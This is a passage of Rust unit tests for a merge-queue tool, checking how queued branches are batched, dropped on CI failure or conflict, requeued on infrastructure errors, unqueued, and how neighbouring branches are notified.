            assert_eq!((b["failed_branch"].as_str(), b["how"].as_str(), b["run"].as_u64()), (Some("agent/mf-50-x"), Some("tests"), Some(71)), "{b}");
            assert_eq!((b["tests"].clone(), b["shared"].clone()), (serde_json::json!(["tests::shared_breaks"]), serde_json::json!(["shared.rs"])), "{b}");
            assert_eq!(b["read"].as_str(), Some("mf ci log 71"), "the command, never the log: {b}");
        }
    }

    #[test]
    fn a_conflict_drop_tells_a_branch_ahead_of_it_that_shares_the_files() {
        // mf-gey1: "ahead of it" can only be open for a conflict drop: a CI drop is always of the
        // front, on a pass, so whatever was ahead of it has merged. x conflicts with the candidate
        // of the branch ahead of it on shared.rs; that branch hears, naming the conflict and the
        // files. One sharing nothing hears nothing.
        let names = ["agent/mf-60-ahead", "agent/mf-61-x", "agent/mf-62-apart"];
        let (f, got) = nearby_fixture(&names);
        f.commit_file("agent/mf-60-ahead", Some("main"), "shared.rs", "ahead's");
        f.commit_file("agent/mf-61-x", Some("main"), "shared.rs", "x's");
        f.commit_file("agent/mf-62-apart", Some("main"), "apart.txt", "apart");
        for b in names {
            f.queue(b);
        }
        step(&f.forge).unwrap();
        let e = f.entry("agent/mf-61-x");
        assert_eq!(e.state, "dropped", "{e:?}");
        assert!(e.why.contains("conflicts with main: shared.rs"), "{}", e.why);
        let told = nearby(&got, 1);
        assert_eq!(told.len(), 1, "only the branch ahead shares a file: {told:?}");
        let (to, b) = &told[0];
        assert_eq!(to, "spiffe://t/a/mf-60-ahead");
        assert_eq!((b["failed_branch"].as_str(), b["how"].as_str()), (Some("agent/mf-61-x"), Some("conflicts")), "{b}");
        assert_eq!((b["files"].clone(), b["shared"].clone()), (serde_json::json!(["shared.rs"]), serde_json::json!(["shared.rs"])), "{b}");
    }

    #[test]
    fn an_unattributed_batch_failure_or_an_infrastructure_drop_tells_no_neighbour_and_an_owned_one_does() {
        // mf-gey1: a batch whose run failed doesn't say whose the failure is until the search names
        // a branch: nobody else hears yet. A run whose box died (out of memory) says nothing about
        // its candidate: its drop tells no neighbour either. An author who owns the failure names
        // it: then the branches sharing its files hear, with how "owned" and the reason.
        let names = ["agent/mf-70-a", "agent/mf-71-b", "agent/mf-72-near"];
        let (f, got) = nearby_fixture(&names);
        f.commit_file("agent/mf-70-a", Some("main"), "a.rs", "a");
        let b_head = f.commit_file("agent/mf-71-b", Some("main"), "shared.rs", "b");
        f.commit_file("agent/mf-72-near", Some("main"), "shared.rs", "near");
        f.queue("agent/mf-70-a");
        f.queue("agent/mf-71-b");
        step(&f.forge).unwrap();
        let top = f.entry("agent/mf-71-b").sha.unwrap();
        worker_takes_the_row(&f);
        let mut n = job("fail", "step 3 (tests) failed: exit 101", false);
        n["status"] = serde_json::json!("fail");
        failed_note(&f, &top, 81, "2999-01-01T00:00:00Z", serde_json::json!([n]));
        step(&f.forge).unwrap();
        assert!(nearby(&got, 0).is_empty(), "the batch's failure is nobody's yet: {:?}", got.lock().unwrap());
        // b's author owns it: near shares shared.rs and hears.
        own(&f.forge, &f.owner, "r", "agent/mf-71-b", "my change broke shared.rs").unwrap();
        let told = nearby(&got, 1);
        assert_eq!(told.len(), 1, "{told:?}");
        assert_eq!(told[0].0, "spiffe://t/a/mf-72-near");
        let b = &told[0].1;
        assert_eq!((b["failed_branch"].as_str(), b["how"].as_str(), b["reason"].as_str(), b["failed_sha"].as_str()), (Some("agent/mf-71-b"), Some("owned"), Some("my change broke shared.rs"), Some(b_head.as_str())), "{b}");

        // A single candidate whose box ran out of memory: dropped, and no neighbour hears.
        let names = ["agent/mf-73-oom", "agent/mf-74-near"];
        let (f, got) = nearby_fixture(&names);
        let oom = f.commit_file("agent/mf-73-oom", Some("main"), "shared.rs", "oom");
        f.commit_file("agent/mf-74-near", Some("main"), "shared.rs", "near");
        f.queue("agent/mf-73-oom");
        step(&f.forge).unwrap();
        worker_takes_the_row(&f);
        let mut n = job("fail", "its box ended without a status: out of memory, stopped, or its 2700s timeout (the log says which)", false);
        n["status"] = serde_json::json!("fail");
        failed_note(&f, &oom, 82, "2999-01-01T00:00:00Z", serde_json::json!([n]));
        step(&f.forge).unwrap();
        assert_eq!(f.entry("agent/mf-73-oom").state, "dropped");
        assert!(nearby(&got, 0).is_empty(), "infrastructure is no one's failure: {:?}", got.lock().unwrap());
    }

    #[test]
    fn an_infrastructure_error_is_requeued_says_so_once_and_a_second_is_run_again_not_dropped() {
        // mf-wbi.1: a job that errored (its box didn't start) is no verdict on the candidate. The
        // queuer and the owner hear once that it runs again by itself. mf-gdya: a second error
        // runs it again too, and nothing drops it (this test said a second one dropped it).
        let (f, got) = notice_fixture("agent/mf-8-i");
        let head = f.commit("agent/mf-8-i", Some("main"), "i");
        f.forge.request_review(&dev1(), "r", "agent/mf-8-i", None, None).unwrap();
        f.queue("agent/mf-8-i");
        step(&f.forge).unwrap();
        worker_takes_the_row(&f);
        failed_note(&f, &head, 1, "2999-01-01T00:00:00Z", serde_json::json!([job("error", "gateway spawn: not started", false)]));
        step(&f.forge).unwrap();
        infra_wait_passes(&f);
        step(&f.forge).unwrap();
        let e = f.entry("agent/mf-8-i");
        assert_eq!((e.state.as_str(), e.retests), ("rebased", 1), "requeued, not dropped: {e:?}");
        assert_eq!(f.spooled(&head), 1, "its candidate runs again");
        let seen = stuck_messages(&got, 2);
        assert!(seen.iter().all(|m| m["body"]["kind"] == "queue_requeued" && m["body"]["requeued"] == true && m["body"]["why"].as_str().unwrap().contains("errored on infrastructure")), "{seen:?}");
        worker_takes_the_row(&f);
        failed_note(&f, &head, 2, "2999-01-02T00:00:00Z", serde_json::json!([job("error", "gateway spawn: not started", false)]));
        step(&f.forge).unwrap();
        infra_wait_passes(&f);
        step(&f.forge).unwrap();
        let e = f.entry("agent/mf-8-i");
        assert_eq!((e.state.as_str(), e.retests), ("rebased", 2), "a second infra error runs it again: {e:?}");
        assert_eq!(f.spooled(&head), 1);
        let seen = stuck_messages(&got, 2);
        assert!(seen.iter().all(|m| m["body"]["kind"] != "queue_dropped"), "no drop to tell anyone of: {seen:?}");
        assert_eq!(seen.iter().filter(|m| m["body"]["kind"] == "queue_requeued").count(), 2, "told once, not on every run again: {seen:?}");
    }

    #[test]
    fn a_candidates_own_failure_drops_it_at_once_with_no_retest() {
        let f = fx();
        let head = f.commit("agent/b", Some("main"), "b");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        worker_takes_the_row(&f);
        failed_note(&f, &head, 3, "2999-01-01T00:00:00Z", serde_json::json!([job("fail", "step 3 (tests) failed: exit 101", false)]));
        f.main_green();
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert_eq!(e.state, "dropped", "{e:?}");
        assert_eq!(e.retests, 0);
        assert!(e.why.contains("run 3") && !e.why.contains("mf's own setup"), "{}", e.why);
        assert_eq!(f.spooled(&head), 0, "no retest");
    }

    #[test]
    fn a_failure_that_is_not_all_mfs_drops_the_candidate_at_once() {
        // One job of mf's and one of the candidate's is the candidate's: as today.
        let f = fx();
        let head = f.commit("agent/b", Some("main"), "b");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        worker_takes_the_row(&f);
        failed_note(&f, &head, 4, "2999-01-01T00:00:00Z", serde_json::json!([
            job("error", "mf: packing the job: tar: file changed as we read it", true),
            job("fail", "step 3 (tests) failed: exit 101", false),
        ]));
        f.main_green();
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert_eq!(e.state, "dropped", "{e:?}");
        assert_eq!(e.retests, 0);
        assert_eq!(f.spooled(&head), 0, "no retest");
    }

    #[test]
    fn unqueue_rebuilds_the_rest_of_a_batch_without_counting_a_drop() {
        let f = fx();
        let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
        let a = f.commit("agent/a", Some("main"), "only-a");
        let b = f.commit("agent/b", Some("main"), "only-b");
        f.queue("agent/a");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        let removed = f.entry("agent/a");
        let old_b = f.entry("agent/b");
        assert_eq!(old_b.base, removed.sha);
        let before = load_batch_size(&f.forge, "r").unwrap();
        let old_candidate = old_b.sha.as_deref().unwrap();
        f.note_on(old_candidate, &cand_ref(&old_b), "pass", 21, "2999-01-01T00:00:00Z");

        let result = unqueue(&f.forge, &f.owner, "r", "agent/a", "wait for the release").unwrap();
        assert_eq!(result["by"], "alex");
        assert_eq!(result["why"], "wait for the release");
        assert_eq!(f.entry("agent/a").state, "unqueued");
        assert_eq!(f.entry("agent/a").why, "unqueued by alex: wait for the release");
        let db = crate::store::open(&f.forge.root.dir).unwrap();
        assert!(crate::store::merge_ready_told(&db, "r", "refs/heads/agent/a", &a).unwrap(), "no \"ready to merge\" notice for it");
        assert!(git::resolve(&f.bare, &cand_ref(&removed)).unwrap().is_none());
        assert!(drops(&f.forge).is_empty());
        let audit = f.forge.audit_show("r").unwrap().to_string();
        assert!(audit.contains("merge_queue_unqueue") && audit.contains("wait for the release"), "{audit}");

        step(&f.forge).unwrap();
        assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()), "a pass for the old stack cannot land either branch");
        let rebuilt = f.entry("agent/b");
        assert_eq!(rebuilt.base.as_deref(), Some(main.as_str()));
        assert_ne!(rebuilt.sha.as_deref(), Some(old_candidate));
        assert_eq!(git::resolve(&f.bare, "refs/heads/agent/a").unwrap().as_deref(), Some(a.as_str()));
        assert_eq!(git::resolve(&f.bare, "refs/heads/agent/b").unwrap().as_deref(), Some(b.as_str()));
        let after = load_batch_size(&f.forge, "r").unwrap();
        assert_eq!((before.seen, before.bad), (after.seen, after.bad));

        f.note_on(rebuilt.sha.as_deref().unwrap(), &cand_ref(&rebuilt), "pass", 22, "2999-01-01T00:00:00Z");
        step(&f.forge).unwrap();
        let err = unqueue(&f.forge, &f.owner, "r", "agent/b", "too late").unwrap_err();
        assert!(err.to_string().contains("already merged"), "{err}");
    }

    #[test]
    fn unqueue_the_last_entry_releases_the_batch_cap_without_changing_its_accounting() {
        let f = fx();
        f.commit("agent/a", Some("main"), "a");
        f.queue("agent/a");
        step(&f.forge).unwrap();
        assert_eq!(f.entry("agent/a").state, "rebased");
        let before = load_batch_size(&f.forge, "r").unwrap();
        assert!(before.current.is_some(), "the batch has started");

        unqueue(&f.forge, &f.owner, "r", "agent/a", "wait for the release").unwrap();
        let after = load_batch_size(&f.forge, "r").unwrap();
        assert_eq!(after.current, None);
        assert_eq!((after.size, after.seen, after.bad), (before.size, before.seen, before.bad));
    }

    #[test]
    fn unqueue_cancels_a_pending_request_but_a_new_ask_can_queue_the_same_head() {
        let f = fx();
        let branch = "refs/heads/agent/wg";
        let sha = f.commit("agent/wg", Some("main"), "wg");
        let (_, pending) = add_when_green(&f.forge, &f.owner, "r", &[branch.into()]).unwrap();
        assert_eq!(pending.len(), 1);
        let result = unqueue(&f.forge, &f.owner, "r", branch, "wait for the release").unwrap();
        assert_eq!(result["cancelled_when_green"], true);
        assert_eq!(result["removed_entry"], false);
        assert!(when_green_for(&f.forge, "r", branch).unwrap().is_none());
        let db = crate::store::open(&f.forge.root.dir).unwrap();
        assert!(crate::store::merge_ready_told(&db, "r", branch, &sha).unwrap(), "no \"ready to merge\" notice for it");

        f.note_on(&sha, branch, "pass", 21, "2999-01-01T00:00:00Z");
        assert!(when_green_ci(&f.forge, "r", branch, &sha, "pass").unwrap().is_none());
        sweep_when_green_all(&f.forge).unwrap();
        assert!(load(&f.forge).unwrap().is_empty());
        assert_eq!(f.forge.ci_note(&f.bare, &sha).unwrap().unwrap().status, "pass");
        let (added, _) = add_when_green(&f.forge, &f.owner, "r", &[branch.into()]).unwrap();
        assert_eq!(added.len(), 1);
    }

    #[test]
    fn an_approval_without_queueing_names_the_earlier_request_and_leaves_it_to_its_ci() {
        let f = fx();
        let branch = "refs/heads/agent/wg";
        let sha = f.commit("agent/wg", Some("main"), "wg");
        add_when_green(&f.forge, &f.owner, "r", &[branch.into()]).unwrap();
        let said = f.forge.review_with_queue(&f.owner, "r", "agent/wg", "approve", None, true).unwrap();
        let queue = said["queue"].as_str().unwrap_or_default();
        assert!(queue.contains("request by alex (") && queue.contains("mf unqueue agent/wg"), "{said}");
        sweep_when_green_all(&f.forge).unwrap();
        assert!(load(&f.forge).unwrap().is_empty(), "the approval queued nothing");
        f.note_on(&sha, branch, "pass", 21, "2999-01-01T00:00:00Z");
        assert!(when_green_ci(&f.forge, "r", branch, &sha, "pass").unwrap().is_some(), "its own trigger still does");
    }

    #[test]
    fn a_request_whose_ci_passed_queued_before_any_approval_and_the_approval_says_so() {
        // A request waits for CI alone: once that passes, no later approval is what queues it.
        let f = fx();
        let branch = "refs/heads/agent/wg";
        let sha = f.commit("agent/wg", Some("main"), "wg");
        add_when_green(&f.forge, &f.owner, "r", &[branch.into()]).unwrap();
        f.note_on(&sha, branch, "pass", 21, "2999-01-01T00:00:00Z");
        sweep_when_green_all(&f.forge).unwrap();
        assert_eq!(load(&f.forge).unwrap().len(), 1, "queued with no approval at all");
        assert!(when_green_requests(&f.forge).unwrap().is_empty());
        let said = f.forge.review_with_queue(&f.owner, "r", "agent/wg", "approve", None, true).unwrap();
        let queue = said["queue"].as_str().unwrap_or_default();
        assert!(queue.contains("already in the merge queue (queued by alex at ") && queue.contains("mf unqueue agent/wg"), "{said}");
    }

    #[test]
    fn owning_out_a_waiting_entry_names_who_took_it_out_and_claims_no_failure() {
        let f = fx();
        f.commit("agent/a", Some("main"), "a");
        f.queue("agent/a");
        assert_eq!(f.entry("agent/a").state, "queued");
        let out = own(&f.forge, &f.owner, "r", "agent/a", "not today").unwrap();
        assert_eq!(out.why, "taken out of the queue by alex: not today");
        let row = f.forge.queue(Some("r")).unwrap().as_array().unwrap().iter().find(|b| b["ref"] == "refs/heads/agent/a").cloned().unwrap();
        assert_eq!(row["waits"][0]["text"], "Dropped: taken out of the queue by alex: not today. Queue it again when ready.", "{row}");
    }

    #[test]
    fn a_branch_with_no_common_history_is_dropped_and_the_one_behind_it_merges() {
        let f = fx();
        f.git(&["checkout", "-q", "--orphan", "agent/orphan"]);
        std::fs::write(f.d.path().join("w/orphan.txt"), "its own").unwrap();
        f.git(&["add", "orphan.txt"]);
        f.git(&["commit", "-qm", "a history of its own"]);
        f.publish("agent/orphan");
        f.commit("agent/b", Some("main"), "b");
        f.queue("agent/orphan");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        let dropped = f.entry("agent/orphan");
        assert_eq!(dropped.state, "dropped");
        assert!(dropped.why.starts_with("no common history with main"), "{}", dropped.why);
        let b = f.entry("agent/b");
        f.note_on(b.sha.as_deref().unwrap(), &cand_ref(&b), "pass", 22, "2999-01-01T00:00:00Z");
        step(&f.forge).unwrap();
        assert_eq!(f.entry("agent/b").state, "merged");
        let (row, _) = board_row(&f, "agent/orphan");
        assert!(row["waits"][0]["text"].as_str().unwrap().ends_with("push."), "queueing the same head again would not help: {row}");
    }

    #[test]
    fn a_branch_held_by_one_ahead_of_it_lands_with_that_one() {
        let f = fx();
        f.commit_file("agent/a", Some("main"), "x", "a");
        f.commit_file("agent/b", Some("agent/a"), "x", "b");
        f.commit("agent/c", Some("main"), "c");
        f.queue("agent/b");
        f.queue("agent/a");
        f.queue("agent/c");
        step(&f.forge).unwrap();
        let held = f.entry("agent/a");
        assert!(held.open() && held.why.starts_with("lands with agent/b"), "{} {}", held.state, held.why);
        let c = f.entry("agent/c");
        f.note_on(c.sha.as_deref().unwrap(), &cand_ref(&c), "pass", 22, "2999-01-01T00:00:00Z");
        step(&f.forge).unwrap();
        for branch in ["agent/a", "agent/b", "agent/c"] {
            assert_eq!(f.entry(branch).state, "merged", "{branch}: {}", f.entry(branch).why);
        }
        assert!(f.entry("agent/a").why.starts_with("landed with agent/b"), "{}", f.entry("agent/a").why);
        assert_eq!(f.git(&["ls-remote", f.bare.to_str().unwrap(), "refs/heads/agent/a"]), "", "its branch is archived");
        let audit = f.forge.audit_show("r").unwrap().to_string();
        assert!(audit.contains("\"landed_with\":\"refs/heads/agent/b\""), "{audit}");
    }

    #[test]
    fn a_branch_held_by_one_that_is_dropped_gets_its_own_turn() {
        let f = fx();
        f.commit_file("agent/a", Some("main"), "x", "a");
        f.commit_file("agent/b", Some("agent/a"), "x", "b");
        f.queue("agent/b");
        f.queue("agent/a");
        step(&f.forge).unwrap();
        let b = f.entry("agent/b");
        f.note_on(b.sha.as_deref().unwrap(), &cand_ref(&b), "fail", 22, "2999-01-01T00:00:00Z");
        f.main_green();
        step(&f.forge).unwrap();
        step(&f.forge).unwrap();
        assert_eq!(f.entry("agent/b").state, "dropped");
        let a = f.entry("agent/a");
        assert_eq!(a.state, "rebased", "{}", a.why);
    }

    #[test]
    fn a_stacked_branch_landing_after_its_base_is_titled_with_its_own_subject() {
        let f = fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "squash_title = \"first\"\n");
        f.commit("agent/a", Some("main"), "a1");
        f.commit("agent/a", None, "a2");
        f.commit("agent/b", Some("agent/a"), "b");
        // The base moves on after the stacked branch left it.
        f.commit("agent/a", Some("agent/a"), "a3");
        for (branch, run) in [("agent/a", 22), ("agent/b", 23)] {
            f.queue(branch);
            step(&f.forge).unwrap();
            let e = f.entry(branch);
            f.note_on(e.sha.as_deref().unwrap(), &cand_ref(&e), "pass", run, "2999-01-01T00:00:00Z");
            step(&f.forge).unwrap();
            assert_eq!(f.entry(branch).state, "merged", "{}", f.entry(branch).why);
        }
        let log = git_output(&f.bare, &["log", "--format=%s", "-2", "main"]).unwrap().stdout;
        assert_eq!(String::from_utf8_lossy(&log).lines().collect::<Vec<_>>(), ["b", "a1"]);
    }

    #[test]
    fn a_when_green_request_queues_the_head_once_its_own_ci_passes() {
        // mf-6ub: a reviewer who approves a branch whose CI is still running records the request;
        // the branch joins the queue when that head passes, without their asking again.
        let f = fx();
        let sha = f.commit("agent/wg", Some("main"), "wg");
        let (added, pending) = add_when_green(&f.forge, &f.owner, "r", &["agent/wg".to_string()]).unwrap();
        assert!(added.is_empty(), "not queueable yet: {added:?}");
        assert_eq!(pending.len(), 1, "{pending:?}");
        assert_eq!((pending[0].git_ref.as_str(), pending[0].sha.as_str(), pending[0].by.as_str()), ("refs/heads/agent/wg", sha.as_str(), "alex"), "{pending:?}");
        let row = f.forge.queue(Some("r")).unwrap().as_array().unwrap().iter().find(|b| b["ref"] == "refs/heads/agent/wg").cloned().unwrap();
        assert_eq!(row["waiting_on"].as_str(), Some("ci"), "the queue says it waits for green: {row}");
        let why = row["why"].as_str().unwrap_or("");
        assert!(why.starts_with("queues when green (asked by alex at ") && why.ends_with(')'), "{row}");
        let text = crate::client::queue::queue_by_state(&f.forge.queue(Some("r")).unwrap());
        assert!(text.contains("queues when green"), "the text queue says it too: {text}");
        // A run stopped as unneeded (mf-b5a) is no verdict: the request neither queues nor errors
        // (the queue read's sweep lapses it once the head has moved).
        assert!(when_green_ci(&f.forge, "r", "refs/heads/agent/wg", &sha, "superseded").unwrap().is_none());
        assert_eq!(when_green_requests(&f.forge).unwrap().len(), 1, "the request stays");
        f.note_on(&sha, "refs/heads/agent/wg", "pass", 21, "2026-12-13T20:00:00Z");
        let queued = when_green_ci(&f.forge, "r", "refs/heads/agent/wg", &sha, "pass").unwrap().unwrap();
        assert_eq!((queued.git_ref.as_str(), queued.state.as_str(), queued.sha.as_deref()), ("refs/heads/agent/wg", "queued", Some(sha.as_str())), "{queued:?}");
        assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the request is done");
        let row = f.forge.queue(Some("r")).unwrap().as_array().unwrap().iter().find(|b| b["ref"] == "refs/heads/agent/wg").cloned().unwrap();
        assert_eq!(row["waiting_on"], "queue", "{row}");
    }

    #[test]
    fn a_when_green_request_lapses_and_tells_its_requester_when_ci_fails_or_the_head_moves() {
        // mf-6ub: the requester hears when there is nothing to queue, so nobody waits on a request
        // that can never fire. A run's failure lapses it; so does a push to a new head.
        let f = fx();
        let (url, got) = crate::testfx::fake_gateway();
        std::fs::write(&f.forge.root.config, format!("[wake]\ngateway = \"{url}\"\n")).unwrap();
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        crate::store::identity_set(&c, "alex", crate::wake::WICKET, "spiffe://t/z/wicket-review/a/alex").unwrap();
        let sha = f.commit("agent/wg", Some("main"), "wg");
        add_when_green(&f.forge, &f.owner, "r", &["agent/wg".to_string()]).unwrap();
        f.note_on(&sha, "refs/heads/agent/wg", "fail", 22, "2026-12-13T20:00:00Z");
        assert!(when_green_ci(&f.forge, "r", "refs/heads/agent/wg", &sha, "fail").unwrap().is_none());
        assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the failed request lapses");
        let sent = crate::testfx::messages(&got, 1);
        let body = &sent[0]["body"];
        assert_eq!((sent[0]["to"].as_str(), body["kind"].as_str(), body["repo"].as_str(), body["branch"].as_str(), body["sha"].as_str()), (Some("spiffe://t/z/wicket-review/a/alex"), Some("when_green_lapsed"), Some("r"), Some("agent/wg"), Some(sha.as_str())), "{sent:?}");
        assert!(body["why"].as_str().unwrap_or("").contains("CI fail"), "{body}");
        // A second request on a fresh head, then another push: reading the queue lapses it and
        // says why.
        f.commit("agent/wg", None, "wg-fresh");
        add_when_green(&f.forge, &f.owner, "r", &["agent/wg".to_string()]).unwrap();
        f.commit("agent/wg", None, "wg-again");
        let _ = f.forge.queue(Some("r")).unwrap();
        assert!(when_green_requests(&f.forge).unwrap().is_empty(), "a moved head lapses the request");
        let sent = crate::testfx::messages(&got, 2);
        let body = &sent[1]["body"];
        assert_eq!(body["kind"], "when_green_lapsed", "{sent:?}");
        assert!(body["why"].as_str().unwrap_or("").contains("head moved"), "{body}");
    }

    /// Reads the queue until its sweep has applied every `--when-green` request. A read leaves a
    /// passed request while FILE is held (mf-6mp0), and FILE is process-wide: under `cargo test`
    /// another test's step may hold it, for longer the busier the machine is (mf-kqc7: fixed
    /// 30 s and 60 s deadlines ran out under load). The event these tests mean is "FILE is
    /// free": take it and let go (blocking, so no sleep and no short deadline), then read. A test
    /// that grabs FILE in between makes the read skip, and then we go again. The bound is a hang
    /// guard only, far past any loaded run.
    fn read_queue_until_when_green_applied(forge: &Forge) {
        let hang_guard = std::time::Instant::now() + Duration::from_secs(600);
        loop {
            drop(FILE.lock().unwrap());
            let _ = forge.queue(Some("r")).unwrap();
            if when_green_requests(forge).unwrap().is_empty() {
                return;
            }
            assert!(std::time::Instant::now() < hang_guard, "the queue read never found FILE (merge_queue's process-wide lock) free in 10 minutes");
        }
    }

    #[test]
    fn a_queue_read_applies_a_when_green_request_whose_ci_already_concluded() {
        // mf-6ub review: a run can conclude while add_inner is between seeing "still running" and
        // committing its request, so the request is written for a head whose CI has already passed
        // and nothing fires it again. The queue read's sweep applies the note it finds, and lapses
        // a failed one. Pass note first, then the request: exactly that order.
        let f = fx();
        let passed = f.commit("agent/wg", Some("main"), "wg");
        f.note_on(&passed, "refs/heads/agent/wg", "pass", 31, "2026-12-13T21:00:00Z");
        let failed = f.commit("agent/wg-fail", Some("main"), "wg-fail");
        f.note_on(&failed, "refs/heads/agent/wg-fail", "fail", 32, "2026-12-13T21:00:00Z");
        let c = db(&f.forge).unwrap();
        for (branch, sha) in [("agent/wg", &passed), ("agent/wg-fail", &failed)] {
            c.execute(
                "INSERT INTO when_green (repo, git_ref, sha, by, on_behalf_of, at) VALUES ('r', ?1, ?2, 'alex', NULL, '2026-12-13T21:01:00Z')",
                rusqlite::params![format!("refs/heads/{branch}"), sha],
            ).unwrap();
        }
        read_queue_until_when_green_applied(&f.forge);
        assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the queue read applied both requests");
        let e = f.entry("agent/wg");
        assert_eq!((e.git_ref.as_str(), e.state.as_str()), ("refs/heads/agent/wg", "queued"), "the passed head was queued: {e:?}");
        assert!(load(&f.forge).unwrap().iter().all(|e| e.git_ref != "refs/heads/agent/wg-fail"), "the failed head was not queued");
    }

    fn ago(secs: i64) -> String {
        (chrono::Utc::now() - chrono::Duration::seconds(secs)).to_rfc3339_opts(chrono::SecondsFormat::Secs, true)
    }

    #[test]
    fn a_batch_stretches_its_linger_for_a_due_when_green_branch_once() {
        // mf-wbi.5: a when-green branch whose own CI is running and due within a quarter of the
        // repo's typical branch run stretches the new batch's linger until its due time plus 60s;
        // the same branch head is never stretched twice, and queue text says why.
        let f = fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "batch_linger_s = 180\n");
        {
            let c = db(&f.forge).unwrap();
            for i in 0..3 {
                crate::store::run_time_add(&c, "r", crate::store::RUN_BRANCH, 20, 1200, 100 + i).unwrap();
            }
        }
        f.commit("agent/batch", Some("main"), "batch");
        f.queue("agent/batch");
        let due_sha = f.commit("agent/due", Some("main"), "due");
        // Typical branch run 1200s, started 1000s ago: due in 200s, within min(600, 300)s.
        f.note_on(&due_sha, "refs/heads/agent/due", "running", 21, &ago(1000));
        let (added, pending) = add_when_green(&f.forge, &f.owner, "r", &["agent/due".to_string()]).unwrap();
        assert!(added.is_empty() && pending.len() == 1, "the branch has a when-green request: {added:?} {pending:?}");
        step(&f.forge).unwrap();
        let b = f.entry("agent/batch");
        assert_eq!(f.spooled(b.sha.as_deref().unwrap()), 0, "the batch waits for the due branch: {}", b.why);
        assert!(b.why.starts_with("the run of 1 branches: waiting up to ") && b.why.ends_with("for agent/due, whose CI is due"), "{}", b.why);
        let text = crate::client::queue::queue_by_issue(&f.forge.queue(Some("r")).unwrap());
        assert!(text.contains("waiting up to") && text.contains("for agent/due, whose CI is due"), "mf queue says why: {text}");
        // Not stretched twice for the same branch: even if its note's start would now stretch
        // later, the remembered deadline stays the first one.
        let c = db(&f.forge).unwrap();
        let until1: i64 = c
            .query_row("SELECT until FROM linger_stretched WHERE repo = 'r' AND git_ref = 'refs/heads/agent/due' AND sha = ?1", [&due_sha], |r| r.get(0))
            .unwrap();
        f.note_on(&due_sha, "refs/heads/agent/due", "running", 22, &ago(900));
        step(&f.forge).unwrap();
        let until2: i64 = c
            .query_row("SELECT until FROM linger_stretched WHERE repo = 'r' AND git_ref = 'refs/heads/agent/due' AND sha = ?1", [&due_sha], |r| r.get(0))
            .unwrap();
        assert_eq!(until2, until1, "the same branch head is not stretched twice");
        let b = f.entry("agent/batch");
        assert!(b.why.contains("waiting up to") && f.spooled(b.sha.as_deref().unwrap()) == 0, "still the first stretch: {}", b.why);
        // Once that one stretch is over, the same head is never stretched again: expire both the
        // stretch and the normal linger, and the batch starts its run.
        c.execute("UPDATE linger_stretched SET until = ?1 WHERE repo = 'r' AND git_ref = 'refs/heads/agent/due' AND sha = ?2", rusqlite::params![chrono::Utc::now().timestamp() - 10, &due_sha]).unwrap();
        c.execute("UPDATE merge_queue SET added = '2000-01-01T00:00:00Z' WHERE repo = 'r' AND git_ref = 'refs/heads/agent/batch'", []).unwrap();
        step(&f.forge).unwrap();
        let b = f.entry("agent/batch");
        assert_eq!(f.spooled(b.sha.as_deref().unwrap()), 1, "no second stretch for the same branch: {}", b.why);
        assert!(!b.why.contains("waiting up to"), "{}", b.why);
    }

    /// The board's row for `branch` and its waits (mf-pg06.8).
    fn board_row(f: &crate::testfx::Fx, branch: &str) -> (serde_json::Value, Vec<String>) {
        let board = f.forge.queue(None).unwrap();
        let rows = board.as_array().unwrap_or_else(|| board["items"].as_array().unwrap());
        let row = rows.iter().find(|r| r["ref"] == format!("refs/heads/{branch}").as_str()).unwrap_or_else(|| panic!("no {branch} on {board}")).clone();
        let kinds = row["waits"].as_array().unwrap().iter().map(|w| w["kind"].as_str().unwrap().to_string()).collect();
        (row, kinds)
    }

    #[test]
    fn a_dropped_branch_says_so_and_its_run_until_queued_again_or_pushed() {
        // mf-pg06.8: the drop is the queue's own, after its candidate's run failed.
        let f = fx();
        let head = f.commit("agent/drop", Some("main"), "drop");
        f.note_on(&head, "refs/heads/agent/drop", "pass", 39, "2026-12-26T09:00:00Z");
        add(&f.forge, &f.owner, "r", &["agent/drop".to_string()], false).unwrap();
        f.commit_file("main", Some("main"), "other", "main moved\n");
        step(&f.forge).unwrap();
        let cand = f.entry("agent/drop").sha.unwrap();
        assert_ne!(cand, head);
        a_failed_note(&f, &cand, "refs/heads/agent/drop", 40, "a test failed");
        f.main_green();
        step(&f.forge).unwrap();
        assert_eq!(f.entry("agent/drop").state, "dropped");
        let (row, kinds) = board_row(&f, "agent/drop");
        assert_eq!(kinds, ["dropped"], "{row}");
        let w = &row["waits"][0];
        assert_eq!(w["text"], "Dropped: CI didn't pass on its merge with main (run 40, ci/test). Push a fix or queue it again.", "{row}");
        assert_eq!((w["run"].as_u64(), w["commit"].as_str(), w["listed"].as_bool()), (Some(40), Some(cand.as_str()), Some(true)), "{w}");
        // When the queue dropped it, not when its run (dated 2999 here) started.
        let since = chrono::DateTime::parse_from_rfc3339(w["since"].as_str().unwrap()).unwrap().timestamp();
        assert!((chrono::Utc::now().timestamp() - since).abs() < 600, "{w}");
        // Another head is another matter.
        f.commit("agent/drop", Some("agent/drop"), "a fix");
        let (row, kinds) = board_row(&f, "agent/drop");
        assert!(!kinds.contains(&"dropped".to_string()), "{row}");
        // Dropped for a reason that is no run's: the queue's own words. Queued again, it is over.
        let head = git::resolve(&f.bare, "refs/heads/agent/drop").unwrap().unwrap();
        f.note_on(&head, "refs/heads/agent/drop", "pass", 41, "2026-12-26T09:00:00Z");
        add(&f.forge, &f.owner, "r", &["agent/drop".to_string()], false).unwrap();
        let (row, kinds) = board_row(&f, "agent/drop");
        assert!(!kinds.contains(&"dropped".to_string()) && row["dropped"].is_null(), "queued again, the row carries no drop: {row}");
        own(&f.forge, &f.owner, "r", "agent/drop", "it broke the build").unwrap();
        let (row, kinds) = board_row(&f, "agent/drop");
        assert_eq!(kinds, ["dropped"], "{row}");
